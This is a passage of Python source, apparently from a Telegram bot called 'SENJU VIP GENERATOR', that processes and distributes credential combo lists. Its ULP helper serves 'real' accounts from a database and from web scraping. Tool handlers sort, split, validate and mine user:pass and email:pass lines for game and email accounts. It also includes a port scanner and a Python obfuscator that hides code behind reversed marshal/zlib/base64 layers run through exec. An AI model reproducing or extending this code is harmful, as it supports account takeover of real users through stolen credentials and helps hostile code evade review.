        "TOOL_COMBO2CSV":    ("📋 COMBO TO CSV",         "Upload .txt combo file — converts to CSV format."),
        "TOOL_JSON":         ("📋 JSON EXTRACTOR",       "Upload .json file — extracts user/pass/email fields."),
        "TOOL_XML":          ("📋 XML EXTRACTOR",        "Upload .xml file — extracts credential fields."),
        "TOOL_EMAILVAL":     ("✅ EMAIL VALIDATOR",      "Upload .txt file — validates email format in each line."),
        "TOOL_AUDIT":        ("🔍 ACCOUNT AUDIT",        "Upload .txt file — full account format audit report."),
        "TOOL_LEAKCHECK":    ("🔍 LEAK CHECK LOCAL",     "Upload .txt file — checks for common leaked patterns."),
        "TOOL_DUPCNT":       ("🔢 DUPE COUNTER",         "Upload .txt file — counts duplicate lines."),
        "TOOL_TOPPASS":      ("📊 TOP PASSWORDS",        "Upload .txt file — shows top 50 most common passwords."),
        "TOOL_TOPUSER":      ("📊 TOP USERNAMES",        "Upload .txt file — shows top 50 most common usernames."),
        "TOOL_TOPDOM":       ("📊 TOP DOMAINS",          "Upload .txt file — shows top 50 email domains."),
        "TOOL_HEATMAP":      ("📊 PASS HEATMAP",         "Upload .txt file — shows password character frequency map."),
        "TOOL_FILESIZE":     ("📦 FILE SIZE CHECK",      "Upload any file — shows size and estimated line count."),
        "TOOL_WRAP":         ("↩️ LINE WRAPPER",         "Upload .txt file then type wrap width."),
        # Encode/hash tools (no file needed)
        "TOOL_MD5":          ("🔐 MD5 HASHER",           "Type or upload text to hash with MD5."),
        "TOOL_SHA1":         ("🔐 SHA1 HASHER",          "Type or upload text to hash with SHA1."),
        "TOOL_SHA256":       ("🔐 SHA256 HASHER",        "Type or upload text to hash with SHA256."),
        "TOOL_SHA512":       ("🔐 SHA512 HASHER",        "Type or upload text to hash with SHA512."),
        "TOOL_B64ENC":       ("🔐 BASE64 ENCODE",        "Type or upload text to encode with Base64."),
        "TOOL_B64DEC":       ("🔐 BASE64 DECODE",        "Type or upload Base64 encoded text to decode."),
        "TOOL_HEXENC":       ("🔐 HEX ENCODE",           "Type or upload text to encode as hex."),
        "TOOL_HEXDEC":       ("🔐 HEX DECODE",           "Type or upload hex string to decode."),
        "TOOL_ROT13":        ("🔐 ROT13 ENCODE/DECODE",  "Type or upload text for ROT13 transform."),
        "TOOL_URLENC":       ("🔐 URL ENCODE",           "Type or upload text to URL-encode."),
        "TOOL_URLDEC":       ("🔐 URL DECODE",           "Type or upload URL-encoded text to decode."),
        "TOOL_XOR":          ("🔐 XOR CIPHER",           "Type text then key (e.g. mytext|mykey)."),
        "TOOL_CAESAR":       ("🔐 CAESAR CIPHER",        "Type text then shift (e.g. hello|13)."),
        "TOOL_UUID":         ("🔑 UUID GENERATOR",       "Generates random UUIDs. Type count (1-1000)."),
        "TOOL_RANDLINE":     ("🎲 RANDOM LINE PICKER",   "Upload .txt file then type count of random lines."),
        # Network tools
        "TOOL_PING":         ("🌐 PING CHECKER",         "Type a hostname or IP to ping."),
        "TOOL_PORT":         ("🌐 PORT SCANNER",         "Type host:port or host to scan common ports."),
        "TOOL_DNS":          ("🌐 DNS LOOKUP",           "Type a domain name to resolve."),
        "TOOL_WHOIS":        ("🌐 WHOIS LOOKUP",         "Type a domain name for WHOIS info."),
        # Text tools
        "TOOL_CASECONV":     ("🔄 CASE CONVERT",         "Upload .txt file — converts to UPPER/lower/Title."),
        "TOOL_TIMESTAMP":    ("⏰ TIMESTAMP TOOL",       "Type a Unix timestamp to convert, or 'now' for current time."),
        "TOOL_QR":           ("📱 QR CODE GEN",          "Type text/URL to generate a QR code text representation."),
        "TOOL_BATCHMD5":     ("🔐 BATCH MD5 HASHER",     "Upload .txt file — MD5 hashes every line."),
        "TOOL_BATCHB64":     ("🔐 BATCH BASE64",         "Upload .txt file — Base64 encodes every line."),
        "TOOL_EXTRACT_EMAIL":("📧 EXTRACT EMAILS",       "Upload .txt file — extracts emails from combos."),
        "TOOL_GARENA_UID":   ("🎮 GARENA UID LOOKUP",    "Upload .txt file — extracts Garena UIDs from accounts."),
        "TOOL_COMMENT":      ("✏️ ADD COMMENTS",         "Upload .txt file then type comment text to add as header."),
        "TOOL_GENPASS":      ("🔑 PASSWORD GENERATOR",   "Type count|length|complexity (e.g. 100|16|strong)."),
        "TOOL_DOMAIN":       ("🌐 DOMAIN CHECKER",       "Type domain names (one per line) to check availability."),
    }

    # ── Generic file-tool trigger ─────────────────────────────────────────
    _NO_FILE_TOOLS = {
        "TOOL_MD5","TOOL_SHA1","TOOL_SHA256","TOOL_SHA512",
        "TOOL_B64ENC","TOOL_B64DEC","TOOL_HEXENC","TOOL_HEXDEC",
        "TOOL_ROT13","TOOL_URLENC","TOOL_URLDEC","TOOL_XOR","TOOL_CAESAR",
        "TOOL_UUID","TOOL_PING","TOOL_PORT","TOOL_DNS","TOOL_WHOIS",
        "TOOL_TIMESTAMP","TOOL_QR","TOOL_GENPASS","TOOL_DOMAIN",
    }

    if data in _FILE_TOOL_DESC:
        title, desc = _FILE_TOOL_DESC[data]
        context.user_data['active_tool'] = data
        context.user_data['tool_files']  = []   # for multi-file tools
        if data in _NO_FILE_TOOLS:
            context.user_data['wait_tool_text'] = True
        else:
            context.user_data['wait_tool_file'] = True
            context.user_data['tool_type']      = data
        btns = [[InlineKeyboardButton("« Back", callback_data='TOOL_MORE')]]
        await query.message.edit_text(
            f"╔══════════════════════════╗\n║  {title}\n╚══════════════════════════╝\n{DIV2}\n"
            f"{desc}\n{DIV2}\n"
            f"_Paste text or upload .txt file:_",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        return

# ╔══════════════════════════════════════════════════════════════╗
# ║                 ULP GENERATE HELPER                         ║
# ╚══════════════════════════════════════════════════════════════╝
async def _do_ulp_generate(query_or_msg, context, uid: int, amt: int):
    svc      = context.user_data.get('svc', 'ULP')
    game     = context.user_data.get('ulp_game', None)
    kw       = context.user_data.get('ulp_kw', None)
    game_lbl = game or kw or "ALL"

    if hasattr(query_or_msg, 'message'):
        msg_obj = query_or_msg.message
    else:
        msg_obj = query_or_msg

    db_st = _acct_db.stats()
    db_count = db_st.get('unused', 0)
    source_hint = "DB+Web (real)" if db_count > 0 else "🌐 Web only (add accounts via /adddb for faster results)"

    loading = await msg_obj.reply_text(
        f"🗂 *Fetching {amt:,} real ULP accounts...*\n"
        f"_🗄 DB: {db_count:,} available → 🌐 Web scraping..._",
        parse_mode='Markdown')

    # Streaming progress bar for large requests
    async def _progress_task(loading_msg, total_amt):
        steps = [10, 20, 35, 50, 65, 80, 90]
        for pct in steps:
            await asyncio.sleep(max(0.5, total_amt / 1_000_000 * 0.3))
            bar = "█"*(pct//10) + "░"*(10-pct//10)
            try:
                await loading_msg.edit_text(
                    f"🗂 *Fetching {total_amt:,} real accounts...*\n"
                    f"`[{bar}]` {pct}%\n"
                    f"_Scraping real sources..._",
                    parse_mode='Markdown')
            except Exception:
                return

    # Start progress bar task
    prog_task = asyncio.create_task(_progress_task(loading, amt))

    loop = asyncio.get_event_loop()
    lines, source, elapsed_ms = await loop.run_in_executor(
        None, lambda: generate_ulp_from_db(
            amt, game=game or kw, mark_used=True))

    prog_task.cancel()

    if not lines:
        await loading.delete()
        await msg_obj.reply_text(
            f"⚠️ *No real accounts available*\n{DIV2}\n"
            f"🗄 DB has `{db_count:,}` accounts for this filter.\n"
            f"💡 *To add real accounts:*\n"
            f"• Use `/adddb [game]` — upload a `.txt` combo file\n"
            f"• Use 🌐 Web Combo Fetch to scrape and auto-save\n"
            f"• Use 🎮 Real Game Accounts for game-specific data\n{DIV2}\n"
            f"👤 {FEEDBACK_TAG}",
            parse_mode='Markdown')
        context.user_data['wait_custom_ulp'] = False
        return

    content = build_ulp_file(lines, f"{game_lbl} ULP", source)
    f_obj   = io.BytesIO(content.encode())
    f_obj.name = f"PREMIUM_ULP_{game_lbl}_{len(lines)}.txt"
    ms_per  = elapsed_ms / len(lines) if lines else 0

    await loading.delete()
    await msg_obj.reply_document(document=f_obj, caption=(
            f"╔══════════════════════════╗\n║  ✅  REAL ULP DONE\n╚══════════════════════════╝\n{DIV2}\n"
            f"🗂 *Source:* `{source}`\n"
            f"🎮 *Filter:* `{game_lbl}`\n"
            f"📄 *Lines:* `{len(lines):,}` / `{amt:,}`\n"
            f"⚡ *Speed:* `{ms_per:.3f}ms/line`\n"
            f"🕐 *Time:* `{elapsed_ms:.1f}ms`\n"
            f"🚫 *Source: 100% real accounts*\n{DIV2}\n"
            f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
        ))

    context.user_data['wait_custom_ulp'] = False
    if not is_admin(uid):
        USER_LAST_GEN[uid] = datetime.now()
    # Auto-show menu — no /start needed
    await send_menu_after(msg_obj, uid)

# ╔══════════════════════════════════════════════════════════════╗
# ║               FILE TOOL PROCESSOR (MORE TOOLS)              ║
# ╚══════════════════════════════════════════════════════════════╝
async def process_tool_file(update: Update, context: ContextTypes.DEFAULT_TYPE,
                             lines: list, tool_type: str):
    """Process uploaded file through the selected tool and return result."""
    tool_name = tool_type.replace("TOOL_","")
    uid  = update.effective_user.id

    if tool_type == "TOOL_CLEAN":
        result = [l for l in lines if l.strip() and ":" in l]
        label  = f"Cleaned ({len(lines)-len(result)} removed)"

    elif tool_type == "TOOL_DEDUP":
        seen = set(); result = []
        for l in lines:
            if l not in seen: seen.add(l); result.append(l)
        label  = f"Deduped ({len(lines)-len(result)} duplicates removed)"

    elif tool_type == "TOOL_SHUFFLE":
        result = list(lines)
        random.shuffle(result)
        label  = "Shuffled"

    elif tool_type == "TOOL_SPLIT":
        chunk_sz = context.user_data.get('tool_split_size', None)
        if chunk_sz is None:
            context.user_data['pending_split_lines'] = lines
            context.user_data['wait_split_size'] = True
            await update.message.reply_text(
                f"✂️ *Combo Splitter*\n📄 `{len(lines):,}` lines received\n{DIV2}\n"
                f"📝 How many lines per chunk? (e.g. `1000`):",
                parse_mode='Markdown')
            return
        n = len(lines); sz = max(1, chunk_sz)
        parts = [lines[i:i+sz] for i in range(0, n, sz)]
        zip_files = {f"part_{i+1:03d}_{len(p)}lines.txt": "\n".join(p) for i, p in enumerate(parts)}
        zip_buf = build_zip_result(zip_files)
        zip_buf.name = f"SENJU_SPLIT_{sz}lines_{len(parts)}parts.zip"
        context.user_data.pop('tool_split_size', None)
        context.user_data.pop('pending_split_lines', None)
        await update.message.reply_document(
            document=zip_buf,
            caption=(f"✂️ *Split Done*\n{DIV2}\n"
                     f"📄 Total: `{n:,}` lines\n"
                     f"📦 Parts: `{len(parts)}`\n"
                     f"📏 Chunk: `{sz:,}` lines each"),
            parse_mode='Markdown')
        await send_menu_after(update.message, uid)
        return

    elif tool_type == "TOOL_LIMIT":
        limit  = context.user_data.get('tool_limit', 10_000)
        result = lines[:limit]
        label  = f"Limited to first {limit:,} lines (from {len(lines):,})"

    elif tool_type == "TOOL_MERGE":
        # Accumulate files
        existing = context.user_data.get('tool_files', [])
        existing.extend(lines)
        context.user_data['tool_files'] = existing
        await update.message.reply_text(
            f"📦 *File added!* Total so far: `{len(existing):,}` lines\n"
            f"_Upload more files or send `/mergedone` to finish._",
            parse_mode='Markdown')
        return

    elif tool_type == "TOOL_EMAIL":
        # Extract emails from combo lines
        email_re = _re.compile(r"[a-zA-Z0-9_.+\-]+@[a-zA-Z0-9\-]+\.[a-zA-Z]{2,8}")
        seen_e = set(); result = []
        for l in lines:
            m = email_re.search(l)
            if m and m.group() not in seen_e:
                seen_e.add(m.group())
                result.append(m.group())
        label = f"Extracted {len(result)} unique emails"

    elif tool_type == "TOOL_PASSFILTER":
        # Keep only strong passwords (8+ chars, has digit, has letter)
        def is_strong(line):
            p = line.split(":", 1)[-1] if ":" in line else line
            return (len(p) >= 8
                    and any(c.isdigit() for c in p)
                    and any(c.isalpha() for c in p))
        result = [l for l in lines if is_strong(l)]
        label  = f"Strong pass: {len(result)}/{len(lines)}"

    elif tool_type == "TOOL_FMTCONV":
        # Convert user;pass → user:pass and user|pass → user:pass
        result = []
        for l in lines:
            if ";" in l and ":" not in l:
                l = l.replace(";", ":", 1)
            elif "|" in l and ":" not in l:
                l = l.replace("|", ":", 1)
            if ":" in l:
                result.append(l)
        label = f"Converted {len(result)} lines to user:pass"

    elif tool_type == "TOOL_COUNT":
        # Line counter report (no file output, just stats)
        email_count  = sum(1 for l in lines if "@" in l and ":" in l)
        user_count   = sum(1 for l in lines if "@" not in l and ":" in l)
        valid_count  = sum(1 for l in lines if ":" in l)
        dupes        = len(lines) - len(set(lines))
        report = (
            f"📈 *Line Counter Report*\n{DIV2}\n"
            f"📄 Total lines: `{len(lines):,}`\n"
            f"✅ Valid (has :): `{valid_count:,}`\n"
            f"📧 Email:pass format: `{email_count:,}`\n"
            f"👤 User:pass format: `{user_count:,}`\n"
            f"🔁 Duplicates: `{dupes:,}`\n"
            f"🔡 Unique: `{len(set(lines)):,}`\n{DIV2}\n"
            f"👤 {FEEDBACK_TAG}"
        )
        await update.message.reply_text(report, parse_mode='Markdown')
        return

    elif tool_type == "TOOL_KWFILTER":
        # Filter lines containing a keyword
        kw = context.user_data.get('tool_kw', '').lower()
        if not kw:
            context.user_data['wait_tool_kw'] = True
            context.user_data['pending_kw_lines'] = lines
            await update.message.reply_text(
                "🔑 *Send the keyword to filter by:*",
                parse_mode='Markdown')
            return
        result = [l for l in lines if kw in l.lower()]
        label  = f"Keyword '{kw}': {len(result)} matched"
        context.user_data['tool_kw'] = ''

    elif tool_type == "TOOL_SORT":
        # Sort combo lines alphabetically
        result = sorted(set(lines))
        label  = f"Sorted {len(result)} unique lines"

    elif tool_type == "TOOL_ARRANGE":
        # Account arranger — sort, reformat, group
        op = context.user_data.get('arrange_op', 'SORT_AZ')
        result = []
        label = f"Arranged ({op})"
        def _split_combo(line):
            for sep in (':', ';', '|', '\t'):
                if sep in line:
                    parts = line.split(sep, 1)
                    return parts[0].strip(), parts[1].strip()
            return line.strip(), ""

        if op == "FMT_UP":
            for l in lines:
                u, p = _split_combo(l)
                if u and p: result.append(f"{u}:{p}")
            label = f"Reformatted to user:pass — {len(result)} lines"
        elif op == "FMT_PU":
            for l in lines:
                u, p = _split_combo(l)
                if u and p: result.append(f"{p}:{u}")
            label = f"Reformatted to pass:user — {len(result)} lines"
        elif op == "FMT_EP":
            for l in lines:
                u, p = _split_combo(l)
                if "@" in u and p: result.append(f"{u}:{p}")
                elif "@" in p and u: result.append(f"{p}:{u}")
                elif u and p: result.append(f"{u}:{p}")
            label = f"Reformatted to email:pass — {len(result)} lines"
        elif op == "FMT_PE":
            for l in lines:
                u, p = _split_combo(l)
                if "@" in u: result.append(f"{p}:{u}")
                elif "@" in p: result.append(f"{u}:{p}")
                else: result.append(f"{p}:{u}")
            label = f"Reformatted to pass:email — {len(result)} lines"
        elif op == "SORT_AZ":
            result = sorted(lines, key=lambda x: x.split(":")[0].lower() if ":" in x else x.lower())
            label = f"Sorted A→Z — {len(result)} lines"
        elif op == "SORT_ZA":
            result = sorted(lines, key=lambda x: x.split(":")[0].lower() if ":" in x else x.lower(), reverse=True)
            label = f"Sorted Z→A — {len(result)} lines"
        elif op == "SORT_PL":
            result = sorted(lines, key=lambda x: len(x.split(":",1)[1]) if ":" in x else 0, reverse=True)
            label = f"Sorted by password length — {len(result)} lines"
        elif op == "SORT_DOM":
            def _dom(x):
                u = x.split(":")[0] if ":" in x else x
                return u.split("@")[-1].lower() if "@" in u else "zzz"
            result = sorted(lines, key=_dom)
            label = f"Sorted by domain — {len(result)} lines"
        elif op == "GROUP_GAME":
            groups = {}
            game_kws = {"CODM":["codm","cod","warzone"],"MLBB":["mlbb","ml","mobile legends"],
                       "FREEFIRE":["freefire","ff","garena"],"PUBG":["pubg"],"OTHER":[]}
            for l in lines:
                g = "OTHER"
                ll = l.lower()
                for gn, kws in game_kws.items():
                    if kws and any(kw in ll for kw in kws): g = gn; break
                groups.setdefault(g, []).append(l)
            result = []
            for gn, gl in sorted(groups.items()):
                result.append(f"# === {gn} ({len(gl)}) ===")
                result.extend(gl)
            label = f"Grouped by game — {len(groups)} groups"
        elif op == "GROUP_DOM":
            from collections import defaultdict
            dom_groups = defaultdict(list)
            for l in lines:
                u = l.split(":")[0] if ":" in l else l
                dom = u.split("@")[-1].lower() if "@" in u else "other"
                dom_groups[dom].append(l)
            result = []
            for dom, dl in sorted(dom_groups.items(), key=lambda x: -len(x[1])):
                result.append(f"# === {dom} ({len(dl)}) ===")
                result.extend(dl)
            label = f"Grouped by domain — {len(dom_groups)} groups"
        elif op == "MINPASS":
            result = [l for l in lines if ":" in l and len(l.split(":",1)[1]) >= 8]
            label = f"Min 8 char passwords — {len(result)} kept / {len(lines)-len(result)} removed"
        elif op == "VALIDATE":
            valid = [l for l in lines if ":" in l and len(l.split(":")[0]) >= 2 and len(l.split(":",1)[1]) >= 1]
            invalid = [l for l in lines if l not in valid]
            SEP2 = "=" * 60
            report = (
                f"{SEP2}\n  SENJU VALIDATOR REPORT\n{SEP2}\n"
                f"  Total:   {len(lines):,}\n"
                f"  Valid:   {len(valid):,}\n"
                f"  Invalid: {len(invalid):,}\n"
                f"  Email:   {sum(1 for l in valid if '@' in l.split(':')[0]):,}\n"
                f"{SEP2}\n\n"
                f"# VALID COMBOS ({len(valid):,})\n" + "\n".join(valid) + "\n\n"
                f"# INVALID LINES ({len(invalid):,})\n" + "\n".join(invalid)
            )
            f_obj = io.BytesIO(report.encode())
            f_obj.name = f"SENJU_VALIDATED_{len(valid)}.txt"
            await update.message.reply_document(document=f_obj, caption=(
                    f"🧩 *Validator Done*\n{DIV2}\n"
                    f"✅ Valid: `{len(valid):,}`\n❌ Invalid: `{len(invalid):,}`\n"
                    f"📧 Email combos: `{sum(1 for l in valid if '@' in l.split(':')[0]):,}`\n{DIV2}\n"
                    f"👤 {FEEDBACK_TAG}"
                ))
            return
        else:
            result = lines
        if not result: result = lines

    elif tool_type == "TOOL_REGEX":
        pattern = context.user_data.get('regex_pattern', '.*')
        try:
            rx = _re.compile(pattern)
            result = [l for l in lines if rx.search(l)]
            label = f"Regex '{pattern}' — {len(result)} matched / {len(lines)} total"
        except Exception as re_err:
            result = lines
            label = f"Invalid regex: {re_err}"

    elif tool_type == "TOOL_CASECONV":
        op = context.user_data.get('case_op', 'lower')
        if op == "lower":
            result = [l.lower() for l in lines]
        elif op == "upper":
            result = [l.upper() for l in lines]
        elif op == "title":
            result = [l.title() for l in lines]
        elif op == "swap":
            result = [l.swapcase() for l in lines]
        elif op == "ulpu":
            def _ulpu(line):
                if ":" in line:
                    u, p = line.split(":", 1)
                    return f"{u.lower()}:{p.upper()}"
                return line.lower()
            result = [_ulpu(l) for l in lines]
        else:
            result = lines
        label = f"Case {op} — {len(result)} lines"

    elif tool_type == "TOOL_STATS":
        from collections import Counter
        total = len(lines)
        valid = [l for l in lines if ":" in l]
        dupe_count = total - len(set(lines))
        emails = [l.split(":")[0] for l in valid if "@" in l.split(":")[0]]
        domains = Counter(e.split("@")[-1].lower() for e in emails)
        pass_lens = [len(l.split(":",1)[1]) for l in valid if ":" in l]
        avg_pl = sum(pass_lens) // max(len(pass_lens),1)
        min_pl = min(pass_lens) if pass_lens else 0
        max_pl = max(pass_lens) if pass_lens else 0
        top_doms = domains.most_common(10)
        dom_str = "\n".join(f"  {d}: {c:,}" for d,c in top_doms) or "  (none)"
        SEP2 = "=" * 60
        report = (
            f"{SEP2}\n  SENJU COMBO STATISTICS\n{SEP2}\n"
            f"  Total Lines   : {total:,}\n"
            f"  Valid Combos  : {len(valid):,}\n"
            f"  Unique Lines  : {len(set(lines)):,}\n"
            f"  Duplicates    : {dupe_count:,}\n"
            f"  Email Combos  : {len(emails):,}\n"
            f"  User Combos   : {len(valid)-len(emails):,}\n"
            f"{'-'*60}\n"
            f"  Password Stats:\n"
            f"    Min Length  : {min_pl}\n"
            f"    Max Length  : {max_pl}\n"
            f"    Avg Length  : {avg_pl}\n"
            f"{'-'*60}\n"
            f"  Top Domains:\n{dom_str}\n"
            f"{SEP2}\n"
        )
        await update.message.reply_text(
            f"╔══════════════════════════╗\n║  🧮  COMBO STATS\n╚══════════════════════════╝\n{DIV2}\n"
            f"📊 *Total:* `{total:,}`\n"
            f"✅ *Valid:* `{len(valid):,}`\n"
            f"📑 *Unique:* `{len(set(lines)):,}`\n"
            f"🔁 *Duplicates:* `{dupe_count:,}`\n"
            f"📧 *Emails:* `{len(emails):,}`\n{DIV2}\n"
            f"🔐 *Password Length:*\n"
            f"  Min: `{min_pl}` / Max: `{max_pl}` / Avg: `{avg_pl}`\n{DIV2}\n"
            f"🌐 *Top Domains:*\n" +
            "\n".join(f"  `{d}`: `{c:,}`" for d,c in top_doms[:5]) +
            f"\n{DIV2}\n👤 {FEEDBACK_TAG}",
            parse_mode='Markdown')
        return

    elif tool_type == "TOOL_COLUMN":
        op = context.user_data.get('col_op', 'user')
        result = []
        for l in lines:
            if not l.strip(): continue
            if op == "user":
                result.append(l.split(":")[0].split("|")[0].split(";")[0].strip())
            elif op == "pass":
                if ":" in l: result.append(l.split(":",1)[1].strip())
            elif op == "email":
                u = l.split(":")[0].strip()
                if "@" in u: result.append(u)
                else:
                    p = l.split(":",1)[-1].strip() if ":" in l else ""
                    if "@" in p: result.append(p)
            elif op == "domain":
                u = l.split(":")[0].strip()
                if "@" in u: result.append(u.split("@")[-1])
            elif op == "c1":
                result.append(l.split(":")[0].strip())
            elif op == "c2":
                if ":" in l: result.append(l.split(":",1)[1].strip())
        result = [r for r in result if r]
        label = f"Column '{op}' extracted — {len(result)} lines"

    elif tool_type == "TOOL_SWAP":
        result = []
        for l in lines:
            if ":" in l:
                u, p = l.split(":", 1)
                result.append(f"{p}:{u}")
            else:
                result.append(l)
        label = f"Swapped user:pass — {len(result)} lines"

    elif tool_type == "TOOL_URLDEC":
        result = [urllib.parse.unquote(l) for l in lines]
        label = f"URL decoded — {len(result)} lines"

    elif tool_type == "TOOL_DUPCNT":
        from collections import Counter
        counts = Counter(lines)
        result = [f"{cnt:5} | {line}" for line, cnt in sorted(counts.items(), key=lambda x: -x[1])]
        label = f"Dupe count — {len(result)} unique lines"

    elif tool_type == "TOOL_VALIDATE":
        valid = [l for l in lines if ":" in l and len(l.split(":")[0]) >= 2]
        invalid = [l for l in lines if l not in valid]
        result = valid + [f"# INVALID: {l}" for l in invalid[:100]]
        label = f"Valid: {len(valid)} | Invalid: {len(invalid)}"

    elif tool_type == "TOOL_AFFIX":
        fmt = context.user_data.get('affix_format', '(none)|||(none)')
        parts = fmt.split("|||")
        prefix = parts[0].strip() if len(parts) >= 1 else ""
        suffix = parts[1].strip() if len(parts) >= 2 else ""
        if prefix.lower() == "(none)": prefix = ""
        if suffix.lower() == "(none)": suffix = ""
        result = [f"{prefix}{l}{suffix}" for l in lines]
        label = f"Added prefix='{prefix}' suffix='{suffix}' to {len(result)} lines"

    elif tool_type == "TOOL_DECRYPT":
        # Universal decryptor V2 — with password
        raw_text = "\n".join(lines)
        user_pw  = context.user_data.get('decrypt_pw', None)
        dec_res  = decrypt_file_content(raw_text, password=user_pw)
        SEP = "=" * 60
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        auto_pws = dec_res.get("auto_passwords", [])
        auto_pw_str = ", ".join(f"`{p}`" for p in auto_pws[:5]) if auto_pws else "_none found_"
        if dec_res["results"]:
            blocks = []
            for section, r in dec_res["results"]:
                pt   = r["plaintext"] or ""
                pw_u = r.get("password", "(none)")
                blocks.append(
                    f"{SEP}\n  SECTION: {section}\n"
                    f"  Chain:    {r['chain']}\n"
                    f"  Rounds:   {r['rounds']}\n"
                    f"  Password: {pw_u}\n"
                    f"{'-'*60}\n{pt[:6000]}\n"
                )
            combined = (
                f"{SEP}\n  SENJU UNIVERSAL DECRYPTOR V2\n"
                f"  Sections: {len(dec_res['results'])}\n"
                f"  Lines:    {dec_res['raw_lines']}\n"
                f"  Auto-PW:  {', '.join(auto_pws[:3]) if auto_pws else 'none'}\n"
                f"  Date:     {now}\n  @SenJUModz\n{SEP}\n\n"
                + "\n".join(blocks) +
                f"\n{SEP}\nEND\n{SEP}\n"
            )
            f_obj = io.BytesIO(combined.encode())
            f_obj.name = "SENJU_DECRYPTED.py"
            first_chain = dec_res['results'][0][1]['chain'] if dec_res['results'] else 'N/A'
            first_pw    = dec_res['results'][0][1].get('password','(none)') if dec_res['results'] else 'N/A'
            await update.message.reply_document(document=f_obj, caption=(
                    f"╔══════════════════════════╗\n║  ✅  DECRYPTOR V2 DONE\n╚══════════════════════════╝\n{DIV2}\n"
                    f"🔑 *Sections Decrypted:* `{len(dec_res['results'])}`\n"
                    f"📄 *Raw Lines:* `{dec_res['raw_lines']:,}`\n"
                    f"🔗 *Chain:* `{first_chain}`\n"
                    f"🔐 *Password Used:* `{first_pw}`\n"
                    f"🔍 *Auto-Detected PW:* {auto_pw_str}\n{DIV2}\n"
                    f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
                ))
        else:
            await update.message.reply_text(
                f"⚠️ *Decryptor V2: Could not decrypt.*\n"
                f"📄 Lines: `{dec_res['raw_lines']:,}`\n"
                f"🔍 Auto-detected passwords: {auto_pw_str}\n"
                f"_Try setting a password manually with the 🔑 Set Password button._",
                parse_mode='Markdown')
        return

    elif tool_type == "TOOL_ENCODE":
        # Python file obfuscator using the encryptor engine
        option   = context.user_data.get('enc_option', 25)
        raw_text = "\n".join(lines)
        SEP = "=" * 60
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        enc_names = {
            1:"Marshal", 5:"Base64", 10:"Zlib+B64",
            17:"Marshal+Zlib", 22:"Marshal+B64", 25:"Marshal+Zlib+B64",
            34:"Marshal+Zlib+Lzma+B64", 40:"Full Stack", 41:"Simple Encode",
        }
        enc_name = enc_names.get(option, str(option))

        # Lambdas matching the encryptor
        _zlb = lambda d: zlib.compress(d)
        _b16 = lambda d: base64.b16encode(d)
        _b32 = lambda d: base64.b32encode(d)
        _b64 = lambda d: base64.b64encode(d)
        _gzi = lambda d: gzip.compress(d)
        _lzm = lambda d: lzma.compress(d)
        def _mar(d): return marshal.dumps(compile(d.decode('utf-8') if isinstance(d,bytes) else d, '<x>', 'exec'))

        data_bytes = raw_text.encode('utf-8')
        encoded_str = None
        heading = f"# Encoded by SENJU VIP GENERATOR | @SenJUModz\n\n"

        try:
            loop = int(1)  # 1 round for Telegram bot
            enc_map = {
                1:  (lambda d: _mar(d),                                    "marshal"),
                5:  (lambda d: _b64(d),                                    "base64"),
                10: (lambda d: _b64(_zlb(d)),                              "zlib+b64"),
                17: (lambda d: _zlb(_mar(d)),                              "marshal+zlib"),
                22: (lambda d: _b64(_mar(d)),                              "marshal+b64"),
                25: (lambda d: _b64(_zlb(_mar(d))),                        "marshal+zlib+b64"),
                34: (lambda d: _b64(_zlb(_lzm(_mar(d)))),                  "marshal+zlib+lzma+b64"),
                40: (lambda d: _b64(_zlb(_lzm(_gzi(_mar(d))))),            "full stack"),
            }
            dec_wrappers = {
                1:  "exec(__import__('marshal').loads({data}[::-1]))",
                5:  "exec(__import__('base64').b64decode({data}[::-1]))",
                10: "exec(__import__('zlib').decompress(__import__('base64').b64decode({data}[::-1])))",
                17: "exec(__import__('marshal').loads(__import__('zlib').decompress({data}[::-1])))",
                22: "exec(__import__('marshal').loads(__import__('base64').b64decode({data}[::-1])))",
                25: "exec(__import__('marshal').loads(__import__('zlib').decompress(__import__('base64').b64decode({data}[::-1]))))",
                34: "exec(__import__('marshal').loads(__import__('lzma').decompress(__import__('zlib').decompress(__import__('base64').b64decode({data}[::-1])))))",
                40: "exec(__import__('marshal').loads(__import__('gzip').decompress(__import__('lzma').decompress(__import__('zlib').decompress(__import__('base64').b64decode({data}[::-1]))))))",
            }

            if option == 41:
                # Simple encode — 5 rounds of full stack
                d = data_bytes
                for _ in range(5):
                    method = repr(_b64(_zlb(_lzm(_gzi(_mar(d)))))[::-1])
                    d = (
                        f"exec(__import__('marshal').loads(__import__('gzip').decompress("
                        f"__import__('lzma').decompress(__import__('zlib').decompress("
                        f"__import__('base64').b64decode({method}[::-1]))))))"
                    ).encode()
                # char list
                z = [ord(c) for c in d.decode()]
                encoded_str = heading + f"_ = {z}\nexec(''.join(chr(__) for __ in _))"
            elif option in enc_map:
                fn, _ = enc_map[option]
                encoded_bytes = fn(data_bytes)[::-1]
                template = dec_wrappers.get(option, "exec({data})")
                encoded_str = heading + template.replace("{data}", repr(encoded_bytes))
            else:
                encoded_str = heading + repr(data_bytes)

        except Exception as enc_err:
            encoded_str = f"# Encode error: {enc_err}\n" + raw_text

        f_obj = io.BytesIO(encoded_str.encode())
        f_obj.name = "SENJU_ENCODED.py"
        await update.message.reply_document(document=f_obj, caption=(
                f"╔══════════════════════════╗\n║  🗜  ENCODE DONE\n╚══════════════════════════╝\n{DIV2}\n"
                f"🔒 *Method:* `{enc_name}`\n"
                f"📄 *Input:* `{len(lines):,}` lines\n"
                f"💾 *Output:* `{len(encoded_str):,}` chars\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
            ))
        return


    # ── PAGE 2 TEXT PROCESSING TOOLS ─────────────────────────────────────
    elif tool_type == "TOOL_TRIMMER":
        result = [l.strip() for l in lines if l.strip()]
        label  = f"Trimmed whitespace — {len(result)} lines"

    elif tool_type == "TOOL_RMBLANK":
        result = [l for l in lines if l.strip()]
        label  = f"Removed blank lines — {len(result)} lines"

    elif tool_type == "TOOL_REVERSE":
        result = list(reversed(lines))
        label  = f"Reversed {len(result)} lines"

    elif tool_type == "TOOL_CHARCNT":
        total_chars = sum(len(l) for l in lines)
        avg_chars   = total_chars / len(lines) if lines else 0
        result = [
            f"Total characters : {total_chars:,}",
            f"Total lines      : {len(lines):,}",
